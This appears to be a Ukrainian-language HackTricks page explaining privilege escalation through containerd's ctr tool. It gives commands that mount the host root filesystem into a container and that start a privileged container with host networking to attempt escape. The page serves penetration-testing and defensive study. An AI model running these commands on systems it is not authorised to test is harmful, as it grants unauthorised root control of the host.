# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Підвищення привілеїв у Containerd (ctr)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Основні відомості

Перейдіть за посиланням, щоб дізнатися **про місце `containerd` і `ctr` у стеку контейнерів**:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

Якщо на хості є команда `ctr` — вбудований у containerd інтерфейс командного рядка:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

Можна переглянути образи, відомі containerd:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

Далі **запустіть один із цих образів, рекурсивно змонтувавши кореневу файлову систему хоста в кореневий каталог контейнера**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

Запустіть контейнер у привілейованому режимі й перевірте, чи вдасться вийти за його межі.\
Запустити привілейований контейнер із мережевим стеком хоста можна так:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` надає процесу ефективні можливості Linux користувача, який його запускає, і вимикає кілька засобів ізоляції, але можливість виходу за межі контейнера залежить від середовища; перевірте її за допомогою методів, наведених на наступній сторінці:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Початок роботи з containerd](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [Реалізація команди ctr image](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [Реалізація команди ctr run](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Документація ядра Linux щодо спільних піддерев](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [Пакет OCI containerd: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [Прапорці команди `ctr` у containerd](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
